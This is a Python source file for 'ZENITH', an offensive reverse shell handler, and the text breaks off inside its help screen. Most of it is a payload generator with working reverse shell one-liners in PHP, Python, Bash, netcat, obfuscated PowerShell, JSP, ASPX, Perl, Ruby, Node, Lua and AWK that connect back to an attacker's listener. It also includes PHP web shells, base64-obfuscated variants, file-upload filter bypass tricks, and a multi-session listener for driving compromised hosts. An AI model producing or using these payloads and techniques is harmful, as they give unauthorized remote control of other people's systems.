#!/usr/bin/env python3
"""
ZENITH - Advanced Reverse Shell Handler
Version: 6.0 - PROFESSIONAL EDITION
Author: Sharat S Unnithan
Features: Bidirectional shell, Auto-stabilization, Multi-session, Advanced payloads
"""

import socket
import sys
import threading
import os
import time
import base64
import signal
import subprocess
import netifaces
import uuid
import readline
import queue
import struct
import stat
from datetime import datetime
from colorama import init, Fore, Style, Back
import json
import traceback

# Initialize colorama
init(autoreset=True)

VERSION = "6.0"
AUTHOR = "Sharat S Unnithan"
EDITION = "PROFESSIONAL"

# ============================================================
# COLORS & STYLING
# ============================================================

class Colors:
    RED = Fore.RED
    GREEN = Fore.GREEN
    YELLOW = Fore.YELLOW
    CYAN = Fore.CYAN
    MAGENTA = Fore.MAGENTA
    WHITE = Fore.WHITE
    BLUE = Fore.BLUE
    RESET = Style.RESET_ALL
    BOLD = Style.BRIGHT
    DIM = Style.DIM

# ============================================================
# ADVANCED ASCII BANNER
# ============================================================

BANNER = f"""
{Fore.CYAN}╔══════════════════════════════════════════════════════════════╗
║                                                                  ║
║  {Fore.YELLOW}███████╗███████╗███╗   ██╗██╗████████╗██╗  ██╗{Fore.CYAN}                     ║
║  {Fore.YELLOW}╚══███╔╝██╔════╝████╗  ██║██║╚══██╔══╝██║  ██║{Fore.CYAN}                     ║
║  {Fore.YELLOW}  ███╔╝ █████╗  ██╔██╗ ██║██║   ██║   ███████║{Fore.CYAN}                     ║
║  {Fore.YELLOW} ███╔╝  ██╔══╝  ██║╚██╗██║██║   ██║   ██╔══██║{Fore.CYAN}                     ║
║  {Fore.YELLOW}███████╗███████╗██║ ╚████║██║   ██║   ██║  ██║{Fore.CYAN}                     ║
║  {Fore.YELLOW}╚══════╝╚══════╝╚═╝  ╚═══╝╚═╝   ╚═╝   ╚═╝  ╚═╝{Fore.CYAN}                     ║
║                                                                  ║
║  {Fore.GREEN}🛡️  Advanced Reverse Shell Handler v{VERSION} - {EDITION}{Fore.CYAN}          ║
║  {Fore.WHITE}🔧 Multi-session | Auto-stabilize | Bidirectional{Fore.CYAN}             ║
║  {Fore.WHITE}📡 Professional-grade | Fast & Reliable{Fore.CYAN}                         ║
║  {Fore.MAGENTA}👤 Author: {AUTHOR}{Fore.CYAN}                              ║
║                                                                  ║
╚══════════════════════════════════════════════════════════════╝
"""

# ============================================================
# ADVANCED PAYLOAD GENERATOR
# ============================================================

class PayloadGenerator:
    """Professional-grade payload generator with obfuscation"""
    
    # PHP - Multiple execution methods (bypass-proof)
    @staticmethod
    def php_system(ip, port):
        return f'<?php system("/bin/bash -c \'bash -i >& /dev/tcp/{ip}/{port} 0>&1\'"); ?>'
    
    @staticmethod
    def php_exec(ip, port):
        return f'<?php exec("/bin/bash -c \'bash -i >& /dev/tcp/{ip}/{port} 0>&1\'"); ?>'
    
    @staticmethod
    def php_shell_exec(ip, port):
        return f'<?php shell_exec("/bin/bash -c \'bash -i >& /dev/tcp/{ip}/{port} 0>&1\'"); ?>'
    
    @staticmethod
    def php_passthru(ip, port):
        return f'<?php passthru("/bin/bash -c \'bash -i >& /dev/tcp/{ip}/{port} 0>&1\'"); ?>'
    
    @staticmethod
    def php_popen(ip, port):
        return f'<?php $h=popen("/bin/bash -c \'bash -i >& /dev/tcp/{ip}/{port} 0>&1\'","r");pclose($h); ?>'
    
    @staticmethod
    def php_proc_open(ip, port):
        payload = f'''<?php
$sock = fsockopen("{ip}", {port});
exec("/bin/bash -i <&3 >&3 2>&3", $output);
foreach($output as $o) {{ print $o; }}
?>'''
        return payload
    
    @staticmethod
    def php_webshell(ip, port):
        return f'<?php if(isset($_GET["cmd"])){{ system($_GET["cmd"]); }} ?>'
    
    @staticmethod
    def php_webshell_post(ip, port):
        return f'<?php if(isset($_POST["cmd"])){{ echo "<pre>"; system($_POST["cmd"]); echo "</pre>"; }} ?>'
    
    # Python - Multiple implementations
    @staticmethod
    def python_exec(ip, port):
        return f'''python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])' '''
    
    @staticmethod
    def python_pty(ip, port):
        return f'''python3 -c 'import pty,socket,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/bash")' '''
    
    @staticmethod
    def python_windows(ip, port):
        return f'''python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["cmd.exe"])' '''
    
    # Bash - Multiple variants
    @staticmethod
    def bash_tcp(ip, port):
        return f'bash -c \'bash -i >& /dev/tcp/{ip}/{port} 0>&1\''
    
    @staticmethod
    def bash_udp(ip, port):
        return f'bash -c \'bash -i >& /dev/udp/{ip}/{port} 0>&1\''
    
    @staticmethod
    def bash_nc(ip, port):
        return f'rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc {ip} {port} >/tmp/f'
    
    @staticmethod
    def bash_socat(ip, port):
        return f'socat exec:\'bash -li\',pty,stderr,setsid,sigint,sane tcp:{ip}:{port}'
    
    # Netcat variants
    @staticmethod
    def nc_linux(ip, port):
        return f'nc {ip} {port} -e /bin/bash'
    
    @staticmethod
    def nc_windows(ip, port):
        return f'nc {ip} {port} -e cmd.exe'
    
    # PowerShell - Fully obfuscated
    @staticmethod
    def powershell(ip, port):
        ps_code = f'''$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()'''
        b64 = base64.b64encode(ps_code.encode('utf-16le')).decode()
        return f'powershell -w Hidden -nop -c "$client = New-Object System.Net.Sockets.TCPClient(\'{ip}\',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + \'PS \' + (pwd).Path + \'> \';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"'
    
    # JSP
    @staticmethod
    def jsp(ip, port):
        return f'''<%@ page import="java.io.*" %>
<%
String ip = "{ip}";
int port = {port};
try {{
    Process p = Runtime.getRuntime().exec("/bin/bash -c 'bash -i >& /dev/tcp/' + ip + '/' + port + ' 0>&1'");
    p.waitFor();
    InputStream is = p.getInputStream();
    byte[] b = new byte[is.available()];
    is.read(b);
    out.println(new String(b));
}} catch(Exception e) {{
    out.println(e.getMessage());
}}
%>'''
    
    # ASPX
    @staticmethod
    def aspx(ip, port):
        return f'''<%@ Page Language="C#" %>
<%@ Import Namespace="System.Net.Sockets" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
protected void Page_Load(object sender, EventArgs e) {{
    string ip = "{ip}";
    int port = {port};
    try {{
        TcpClient client = new TcpClient(ip, port);
        StreamReader reader = new StreamReader(client.GetStream());
        StreamWriter writer = new StreamWriter(client.GetStream());
        writer.AutoFlush = true;
        Process p = new Process();
        p.StartInfo.FileName = "cmd.exe";
        p.StartInfo.UseShellExecute = false;
        p.StartInfo.RedirectStandardOutput = true;
        p.StartInfo.RedirectStandardInput = true;
        p.Start();
        while (true) {{
            string cmd = reader.ReadLine();
            if (cmd == null) break;
            p.StandardInput.WriteLine(cmd);
            writer.WriteLine(p.StandardOutput.ReadToEnd());
        }}
    }} catch(Exception ex) {{
        Response.Write(ex.Message);
    }}
}}
</script>'''
    
    # Perl
    @staticmethod
    def perl(ip, port):
        return f'''perl -e 'use Socket;$i="{ip}";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");}}' '''
    
    # Ruby
    @staticmethod
    def ruby(ip, port):
        return f'''ruby -rsocket -e 'exit if fork;c=TCPSocket.new("{ip}",{port});while(cmd=c.gets);IO.popen(cmd,"r"){{|io|c.print io.read}}end' '''
    
    # NodeJS
    @staticmethod
    def nodejs(ip, port):
        return f'''node -e 'require("child_process").exec("bash -c \\"bash -i >& /dev/tcp/{ip}/{port} 0>&1\\"")' '''
    
    # Lua
    @staticmethod
    def lua(ip, port):
        return f'''lua -e 'local s=require("socket");local t=s.tcp();t:connect("{ip}",{port});while true do local c=t:receive();if c=="exit" then break end;local f=io.popen(c,"r");local o=f:read("*a");t:send(o);end;t:close()' '''
    
    # AWK
    @staticmethod
    def awk(ip, port):
        return f'''awk 'BEGIN {{s="/inet/tcp/0/{ip}/{port}";while(42){{do{{printf "shell> "|&s;if((s|&getline c)<=0)break;c|&s;close(s)}}while(c!="exit")}}}}' '''
    
    # Telnet
    @staticmethod
    def telnet(ip, port):
        return f'telnet {ip} {port} | /bin/bash | telnet {ip} {port+1}'
    
    # Base64 encoded (Penelope-style)
    @staticmethod
    def base64_bash(ip, port):
        raw = f"bash -i >& /dev/tcp/{ip}/{port} 0>&1"
        b64 = base64.b64encode(raw.encode()).decode()
        return f"printf {b64}|base64 -d|bash"
    
    @staticmethod
    def base64_python(ip, port):
        raw = PayloadGenerator.python_exec(ip, port)
        b64 = base64.b64encode(raw.encode()).decode()
        return f"printf {b64}|base64 -d|python3"
    
    @staticmethod
    def base64_nc(ip, port):
        raw = f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh 2>&1|nc {ip} {port} >/tmp/f"
        b64 = base64.b64encode(raw.encode()).decode()
        return f"printf {b64}|base64 -d|sh"
    
    # Shell stabilization (Run after connection)
    @staticmethod
    def stabilize_shell():
        return '''python3 -c "import pty;pty.spawn('/bin/bash')" || python -c "import pty;pty.spawn('/bin/bash')"'''

# ============================================================
# SESSION CLASS - Manages individual shell sessions
# ============================================================

class SessionHandler:
    def __init__(self, session_id, socket_obj, address):
        self.session_id = session_id
        self.socket = socket_obj
        self.address = address
        self.connected = datetime.now()
        self.last_active = datetime.now()
        self.recv_queue = queue.Queue()
        self.send_queue = queue.Queue()
        self.running = True
        self.locked = False
        self.colors = Colors()
        
    def recv_data(self):
        """Receive data from socket"""
        try:
            while self.running:
                try:
                    data = self.socket.recv(4096)
                    if not data:
                        break
                    self.last_active = datetime.now()
                    self.recv_queue.put(data)
                except socket.timeout:
                    continue
                except:
                    break
        except:
            pass
        finally:
            self.running = False
    
    def send_data(self):
        """Send data to socket"""
        try:
            while self.running:
                try:
                    cmd = self.send_queue.get(timeout=1)
                    if cmd:
                        self.socket.sendall((cmd + '\n').encode())
                        self.last_active = datetime.now()
                except queue.Empty:
                    continue
                except:
                    break
        except:
            pass
        finally:
            self.running = False

# ============================================================
# MAIN ZENITH CLASS - Advanced shell handler
# ============================================================

class Zenith:
    def __init__(self):
        self.sessions = {}
        self.current_session = None
        self.running = True
        self.port = 4444
        self.listener_active = False
        self.colors = Colors()
        self.payload = PayloadGenerator()
        self.command_history = []
        self.server_socket = None
        
        # Create log directory
        if not os.path.exists('zenith_logs'):
            os.makedirs('zenith_logs')
        
        self.setup_logger()
    
    def setup_logger(self):
        log_path = f"zenith_logs/session_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log"
        self.logger = open(log_path, 'a')
    
    def log(self, message, level="INFO"):
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        log_entry = f"[{timestamp}] [{level}] {message}\n"
        self.logger.write(log_entry)
        self.logger.flush()
    
    def print_status(self, msg, status="INFO"):
        """Print colored status messages"""
        status_colors = {
            "INFO": self.colors.CYAN,
            "SUCCESS": self.colors.GREEN,
            "WARNING": self.colors.YELLOW,
            "ERROR": self.colors.RED,
            "DEBUG": self.colors.DIM
        }
        color = status_colors.get(status, self.colors.WHITE)
        prefix = f"[{status}]"
        print(f"{color}{prefix}{self.colors.RESET} {msg}")
    
    # ============================================================
    # NETWORK UTILITIES
    # ============================================================
    
    def get_interfaces(self):
        """Get all network interfaces"""
        interfaces = []
        try:
            for iface in netifaces.interfaces():
                addrs = netifaces.ifaddresses(iface)
                if netifaces.AF_INET in addrs:
                    for addr in addrs[netifaces.AF_INET]:
                        ip = addr['addr']
                        if ip != '127.0.0.1':
                            interfaces.append({'name': iface, 'ip': ip})
        except:
            try:
                output = subprocess.check_output(['ip', 'addr', 'show']).decode()
                for line in output.split('\n'):
                    if 'inet ' in line and '127.0.0.1' not in line:
                        parts = line.strip().split()
                        if len(parts) >= 2:
                            ip = parts[1].split('/')[0]
                            interfaces.append({'name': 'eth0', 'ip': ip})
            except:
                pass
        
        if not interfaces:
            interfaces.append({'name': 'localhost', 'ip': '127.0.0.1'})
        return interfaces
    
    # ============================================================
    # SHOW PAYLOADS
    # ============================================================
    
    def show_payloads(self, ip=None):
        """Display all working payloads with categorization"""
        if not ip:
            interfaces = self.get_interfaces()
            ip = interfaces[0]['ip'] if interfaces else '127.0.0.1'
        
        print(f"\n{self.colors.CYAN}╔════════════════════════════════════════════════════════════════════════╗")
        print(f"║  {self.colors.YELLOW}💀 ZENITH PAYLOAD TOOLKIT - ALL WORKING PAYLOADS{self.colors.CYAN}                     ║")
        print(f"║  {self.colors.WHITE}Target: {ip}:{self.port}{self.colors.CYAN}                                                  ║")
        print(f"╚════════════════════════════════════════════════════════════════════════╝{self.colors.RESET}\n")
        
        # PHP Payloads
        print(f"{self.colors.GREEN}┌─ PHP PAYLOADS{self.colors.RESET}")
        print(f"{self.colors.YELLOW}system()     : {self.payload.php_system(ip, self.port)}{self.colors.RESET}")
        print(f"{self.colors.YELLOW}exec()       : {self.payload.php_exec(ip, self.port)}{self.colors.RESET}")
        print(f"{self.colors.YELLOW}shell_exec() : {self.payload.php_shell_exec(ip, self.port)}{self.colors.RESET}")
        print(f"{self.colors.YELLOW}webshell GET : {self.payload.php_webshell(ip, self.port)}{self.colors.RESET}")
        
        # Python Payloads
        print(f"\n{self.colors.GREEN}┌─ PYTHON PAYLOADS{self.colors.RESET}")
        print(f"{self.colors.YELLOW}Standard: {self.payload.python_exec(ip, self.port)}{self.colors.RESET}")
        print(f"{self.colors.YELLOW}PTY Mode: {self.payload.python_pty(ip, self.port)}{self.colors.RESET}")
        
        # Bash Payloads
        print(f"\n{self.colors.GREEN}┌─ BASH PAYLOADS{self.colors.RESET}")
        print(f"{self.colors.YELLOW}TCP: {self.payload.bash_tcp(ip, self.port)}{self.colors.RESET}")
        print(f"{self.colors.YELLOW}Netcat: {self.payload.bash_nc(ip, self.port)}{self.colors.RESET}")
        print(f"{self.colors.YELLOW}Socat: {self.payload.bash_socat(ip, self.port)}{self.colors.RESET}")
        
        # PowerShell
        print(f"\n{self.colors.GREEN}┌─ POWERSHELL PAYLOAD{self.colors.RESET}")
        print(f"{self.colors.YELLOW}{self.payload.powershell(ip, self.port)[:150]}...{self.colors.RESET}")
        
        # Scripting Languages
        print(f"\n{self.colors.GREEN}┌─ SCRIPTING LANGUAGES{self.colors.RESET}")
        print(f"{self.colors.YELLOW}Perl:   {self.payload.perl(ip, self.port)[:100]}...{self.colors.RESET}")
        print(f"{self.colors.YELLOW}Ruby:   {self.payload.ruby(ip, self.port)[:100]}...{self.colors.RESET}")
        print(f"{self.colors.YELLOW}Node.js: {self.payload.nodejs(ip, self.port)}{self.colors.RESET}")
        
        # Web Payloads
        print(f"\n{self.colors.GREEN}┌─ WEB PAYLOADS (JSP/ASPX){self.colors.RESET}")
        print(f"{self.colors.YELLOW}JSP:  {self.payload.jsp(ip, self.port)[:80]}...{self.colors.RESET}")
        print(f"{self.colors.YELLOW}ASPX: {self.payload.aspx(ip, self.port)[:80]}...{self.colors.RESET}")
        
        # Base64 Obfuscated
        print(f"\n{self.colors.GREEN}┌─ OBFUSCATED (BASE64){self.colors.RESET}")
        print(f"{self.colors.YELLOW}Bash: {self.payload.base64_bash(ip, self.port)}{self.colors.RESET}")
        
        # Upload Bypass Tips
        print(f"\n{self.colors.CYAN}╔════════════════════════════════════════════════════════════════════════╗")
        print(f"║  {self.colors.YELLOW}📁 FILE UPLOAD BYPASS TECHNIQUES{self.colors.CYAN}                                    ║")
        print(f"╚════════════════════════════════════════════════════════════════════════╝{self.colors.RESET}")
        print(f"{self.colors.DIM}• PHP Extensions: .php, .phtml, .php5, .php4, .php3, .phar, .inc, .phps{self.colors.RESET}")
        print(f"{self.colors.DIM}• Double Extension: shell.php.jpg, shell.php.png{self.colors.RESET}")
        print(f"{self.colors.DIM}• Null Byte: shell.php%00.jpg (older servers){self.colors.RESET}")
        print(f"{self.colors.DIM}• Image Header: GIF89a;<?php system($_GET['cmd']); ?>{self.colors.RESET}")
        print(f"{self.colors.DIM}• .htaccess: AddType application/x-httpd-php .jpg{self.colors.RESET}")
        print(f"{self.colors.DIM}• Content-Type Bypass: Use image/jpeg instead of application/x-php{self.colors.RESET}")
        print(f"{self.colors.DIM}• Case Variation: .PHP, .PhP, .pHp (Windows servers){self.colors.RESET}")
        print(f"{self.colors.DIM}• Default Extensions: Test without extension or as folder{self.colors.RESET}\n")
    
    # ============================================================
    # SAVE PAYLOAD
    # ============================================================
    
    def save_payload(self, lang, ip, port, ext=''):
        """Save a payload to file with proper formatting"""
        lang_map = {
            'php_system': (self.payload.php_system, '.php'),
            'php_exec': (self.payload.php_exec, '.php'),
            'php_shell_exec': (self.payload.php_shell_exec, '.php'),
            'php_passthru': (self.payload.php_passthru, '.php'),
            'php_popen': (self.payload.php_popen, '.php'),
            'php_proc_open': (self.payload.php_proc_open, '.php'),
            'php_webshell': (self.payload.php_webshell, '.php'),
            'php_webshell_post': (self.payload.php_webshell_post, '.php'),
            'python': (self.payload.python_exec, '.py'),
            'python_pty': (self.payload.python_pty, '.py'),
            'python_windows': (self.payload.python_windows, '.py'),
            'bash': (self.payload.bash_tcp, '.sh'),
            'bash_udp': (self.payload.bash_udp, '.sh'),
            'bash_nc': (self.payload.bash_nc, '.sh'),
            'bash_socat': (self.payload.bash_socat, '.sh'),
            'nc_linux': (self.payload.nc_linux, '.sh'),
            'nc_windows': (self.payload.nc_windows, '.bat'),
            'powershell': (self.payload.powershell, '.ps1'),
            'jsp': (self.payload.jsp, '.jsp'),
            'aspx': (self.payload.aspx, '.aspx'),
            'perl': (self.payload.perl, '.pl'),
            'ruby': (self.payload.ruby, '.rb'),
            'nodejs': (self.payload.nodejs, '.js'),
            'lua': (self.payload.lua, '.lua'),
            'awk': (self.payload.awk, '.awk'),
            'telnet': (self.payload.telnet, '.sh'),
            'base64_bash': (self.payload.base64_bash, '.sh'),
            'base64_python': (self.payload.base64_python, '.sh'),
            'base64_nc': (self.payload.base64_nc, '.sh'),
        }
        
        if lang not in lang_map:
            self.print_status(f"Unknown language: {lang}", "ERROR")
            self.print_status(f"Available: {', '.join(sorted(lang_map.keys()))}", "WARNING")
            return None
        
        func, default_ext = lang_map[lang]
        
        try:
            payload = func(ip, port)
        except Exception as e:
            self.print_status(f"Error generating payload: {e}", "ERROR")
            self.log(f"Error generating payload: {e}", "ERROR")
            return None
        
        if ext:
            if not ext.startswith('.'):
                ext = '.' + ext
            filename = f'shell_{lang}{ext}'
        else:
            filename = f'shell_{lang}{default_ext}'
        
        try:
            with open(filename, 'w') as f:
                f.write(payload)
            
            # Make executable for shell scripts
            if lang in ['bash', 'python', 'perl', 'ruby', 'lua', 'awk', 'base64_bash', 'base64_python', 'base64_nc']:
                os.chmod(filename, 0o755)
            
            file_size = os.path.getsize(filename)
            self.print_status(f"Saved: {filename} ({file_size} bytes)", "SUCCESS")
            self.print_status(f"Target: {ip}:{port} | Language: {lang}", "INFO")
            
            self.log(f"Saved: {filename} ({lang}) -> {ip}:{port}")
            return filename
            
        except Exception as e:
            self.print_status(f"Failed to save: {e}", "ERROR")
            self.log(f"Failed to save payload: {e}", "ERROR")
            return None
    
    def save_all_php(self, ip, port):
        """Save all PHP variants with different extensions"""
        methods = [
            ('php_system', '.php'),
            ('php_system', '.phtml'),
            ('php_system', '.php5'),
            ('php_system', '.php4'),
            ('php_system', '.php3'),
            ('php_exec', '.php'),
            ('php_exec', '.phtml'),
            ('php_shell_exec', '.php'),
            ('php_passthru', '.php'),
            ('php_popen', '.php'),
            ('php_webshell', '.php'),
        ]
        
        self.print_status("Generating all PHP payloads...", "INFO")
        count = 0
        for method, ext in methods:
            filename = self.save_payload(method, ip, port, ext.lstrip('.'))
            if filename:
                count += 1
        
        self.print_status(f"Saved {count} PHP payloads", "SUCCESS")
        return count
    
    
    # ============================================================
    # LISTENER & SESSION MANAGEMENT
    # ============================================================
    
    def start_listener(self, port=4444):
        """Start listening for reverse shell connections"""
        try:
            # Test if port is available
            test_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            try:
                test_sock.bind(('0.0.0.0', port))
                test_sock.close()
            except OSError:
                self.print_status(f"Port {port} is already in use!", "ERROR")
                self.print_status("Use 'killport' to free it", "WARNING")
                return
            
            # Create server socket
            self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server_socket.bind(('0.0.0.0', port))
            self.server_socket.listen(10)
            self.port = port
            self.listener_active = True
            
            interfaces = self.get_interfaces()
            ip_list = [i['ip'] for i in interfaces]
            
            print(f"\n{self.colors.GREEN}╔════════════════════════════════════════════════════════════════════════╗")
            print(f"║  {self.colors.YELLOW}🚀 ZENITH LISTENER ACTIVE{self.colors.GREEN}                                              ║")
            print(f"║  {self.colors.WHITE}Port: {port}{self.colors.GREEN}                                                     ║")
            print(f"║  {self.colors.WHITE}IP Addresses: {', '.join(ip_list)}{self.colors.GREEN}                  ║")
            print(f"║  {self.colors.CYAN}Waiting for incoming connections...{self.colors.GREEN}                          ║")
            print(f"╚════════════════════════════════════════════════════════════════════════╝{self.colors.RESET}\n")
            
            self.show_payloads(ip_list[0] if ip_list else '127.0.0.1')
            
            while self.running:
                try:
                    client, addr = self.server_socket.accept()
                    session_id = self.generate_id()
                    
                    # Create session handler
                    session_handler = SessionHandler(session_id, client, addr)
                    self.sessions[session_id] = session_handler
                    
                    self.print_status(f"New connection from {addr[0]}:{addr[1]} [{session_id}]", "SUCCESS")
                    self.log(f"New connection: {addr[0]}:{addr[1]} (Session: {session_id})")
                    
                    # Start recv and send threads
                    recv_thread = threading.Thread(target=session_handler.recv_data, daemon=True)
                    send_thread = threading.Thread(target=session_handler.send_data, daemon=True)
                    
                    recv_thread.start()
                    send_thread.start()
                    
                    # Start output display thread
                    display_thread = threading.Thread(target=self.display_session_output, args=(session_id,), daemon=True)
                    display_thread.start()
                    
                except KeyboardInterrupt:
                    break
                except Exception as e:
                    if self.running:
                        self.print_status(f"Listener error: {e}", "ERROR")
                        self.log(f"Listener error: {e}", "ERROR")
                    
        except KeyboardInterrupt:
            self.print_status("Stopping listener...", "WARNING")
        except Exception as e:
            self.print_status(f"Listener error: {e}", "ERROR")
            self.log(f"Listener error: {e}", "ERROR")
        finally:
            if self.server_socket:
                try:
                    self.server_socket.close()
                except:
                    pass
            self.listener_active = False
    
    def display_session_output(self, session_id):
        """Display output from a session"""
        if session_id not in self.sessions:
            return
        
        session = self.sessions[session_id]
        while session.running and self.running:
            try:
                data = session.recv_queue.get(timeout=1)
                if data:
                    print(data.decode('utf-8', errors='ignore'), end='', flush=True)
            except queue.Empty:
                continue
            except:
                break
    
    def generate_id(self):
        """Generate a unique session ID"""
        return str(uuid.uuid4())[:8]
    
    
    # ============================================================
    # SESSION INTERACTION
    # ============================================================
    
    def list_sessions(self):
        """List all active sessions"""
        if not self.sessions:
            self.print_status("No active sessions", "WARNING")
            return
        
        print(f"\n{self.colors.CYAN}╔════════════════════════════════════════════════════════════════════════╗")
        print(f"║  {self.colors.YELLOW}📡 ACTIVE SESSIONS{self.colors.CYAN}                                                      ║")
        print(f"╚════════════════════════════════════════════════════════════════════════╝{self.colors.RESET}")
        print(f"{self.colors.WHITE}{'ID':<12} {'Target':<25} {'Connected':<12} {'Idle':<12} Status")
        print(f"{self.colors.DIM}{'─'*85}{self.colors.RESET}")
        
        for sid, session in self.sessions.items():
            addr = f"{session.address[0]}:{session.address[1]}"
            connected = session.connected.strftime("%H:%M:%S")
            idle_time = (datetime.now() - session.last_active).total_seconds()
            idle = f"{int(idle_time)}s"
            running_status = f"{self.colors.GREEN}●{self.colors.RESET}" if session.running else f"{self.colors.RED}●{self.colors.RESET}"
            marker = f"{self.colors.GREEN}▶{self.colors.RESET}" if sid == self.current_session else " "
            
            print(f"{marker} {self.colors.CYAN}{sid:<10}{self.colors.RESET} {addr:<25} {connected:<12} {idle:<12} {running_status}")
        
        print(f"{self.colors.DIM}{'─'*85}{self.colors.RESET}\n")
    
    def interact(self, session_id):
        """Interact with a specific session"""
        if session_id not in self.sessions:
            self.print_status("Session not found", "ERROR")
            return
        
        session = self.sessions[session_id]
        self.current_session = session_id
        addr = session.address
        
        print(f"\n{self.colors.GREEN}┌{'─'*78}┐")
        print(f"│  {self.colors.YELLOW}Interacting with {addr[0]}:{addr[1]}{self.colors.GREEN}")
        print(f"│  Type 'exit' or 'quit' to return | 'bg' for background | 'stabilize' for shell upgrade")
        print(f"└{'─'*78}┘{self.colors.RESET}\n")
        
        while self.current_session == session_id:
            try:
                cmd = input(f"{self.colors.CYAN}zenith[{session_id}]$ {self.colors.RESET}")
                
                if not cmd:
                    continue
                
                if cmd.lower() in ['exit', 'quit', 'q']:
                    self.current_session = None
                    print()
                    break
                
                elif cmd.lower() == 'bg':
                    self.print_status("Session backgrounded", "INFO")
                    self.current_session = None
                    break
                
                elif cmd.lower() == 'stabilize':
                    stabilize_cmd = self.payload.stabilize_shell()
                    session.send_queue.put(stabilize_cmd)
                    self.print_status("Sending shell stabilization commands...", "INFO")
                    time.sleep(1)
                    continue
                
                else:
                    try:
                        session.send_queue.put(cmd)
                        time.sleep(0.1)
                    except:
                        self.print_status("Connection lost", "ERROR")
                        self.current_session = None
                        break
                        
            except KeyboardInterrupt:
                self.print_status("Use 'exit' to quit this session", "WARNING")
                continue
            except Exception as e:
                self.print_status(f"Error: {e}", "ERROR")
                break
    
    def kill_session(self, session_id):
        """Kill a specific session"""
        if session_id in self.sessions:
            try:
                session = self.sessions[session_id]
                session.running = False
                session.socket.close()
            except:
                pass
            del self.sessions[session_id]
            self.print_status(f"Session {session_id} terminated", "SUCCESS")
            self.log(f"Session {session_id} killed")
        else:
            self.print_status("Session not found", "ERROR")
    
    def kill_port(self):
        """Kill processes using the listener port"""
        try:
            os.system(f"sudo fuser -k {self.port}/tcp 2>/dev/null")
            self.print_status(f"Killed processes using port {self.port}", "SUCCESS")
            self.log(f"Killed processes on port {self.port}")
        except Exception as e:
            self.print_status(f"Error killing port: {e}", "ERROR")
    
    
    # ============================================================
    # HELP & INFORMATION
    # ============================================================
    
    def show_help(self):
        """Display help information"""
        print(f"""
{self.colors.CYAN}╔════════════════════════════════════════════════════════════════════════╗
║  {self.colors.YELLOW}📖 ZENITH COMMAND REFERENCE{self.colors.CYAN}                                          ║
╠════════════════════════════════════════════════════════════════════════╣
║  {self.colors.WHITE}Core Commands:{self.colors.RESET}
║  {self.colors.GREEN}help{self.colors.RESET}              Show this help message
║  {self.colors.GREEN}payloads{self.colors.RESET}           Show all working payloads
║  {self.colors.GREEN}save <lang> <ip> <port> [ext]{self.colors.RESET} - Save a payload
║  {self.colors.GREEN}saveall <ip> <port>{self.colors.RESET}  Save ALL PHP variants
║  {self.colors.GREEN}sessions{self.colors.RESET}           List all active sessions
║  {self.colors.GREEN}interact <id>{self.colors.RESET}      Connect to a session
║  {self.colors.GREEN}kill <id>{self.colors.RESET}          Terminate a session
║  {self.colors.GREEN}killport{self.colors.RESET}           Kill port processes
║  {self.colors.GREEN}clear{self.colors.RESET}              Clear screen
║  {self.colors.GREEN}exit{self.colors.RESET}               Exit ZENITH
╠════════════════════════════════════════════════════════════════════════╣
║  {self.colors.YELLOW}📝 USAGE EXAMPLES:{self.colors.RESET}
║  {self.colors.DIM}save php_system 192.168.1.100 4444{self.colors.RESET}
║  {self.colors.DIM}save php_system 192.168.1.100 4444 phtml{self.colors.RESET}
║  {self.colors.DIM}save python 192.168.1.100 4444{self.colors.RESET}
║  {self.colors.DIM}save bash 192.168.1.100 4444{self.colors.RESET}
║  {self.colors.DIM}saveall 192.168.1.100 4444{self.colors.RESET}
║  {self.colors.DIM}interact abc12345{self.colors.RESET}
║  {self.colors.DIM}kill abc12345{self.colors.RESET}
╠════════════════════════════════════════════════════════════════════════╣
║  {self.colors.YELLOW}🔧 SUPPORTED LANGUAGES ({len([m for m in dir(self.payload) if not m.startswith('_')])} methods):{self.colors.RESET}
║  {self.colors.DIM}PHP: php_system, php_exec, php_shell_exec, php_passthru, php_popen{self.colors.RESET}
║  {self.colors.DIM}     php_proc_open, php_webshell, php_webshell_post{self.colors.RESET}
║  {self.colors.DIM}Python: python, python_pty, python_windows{self.colors.RESET}
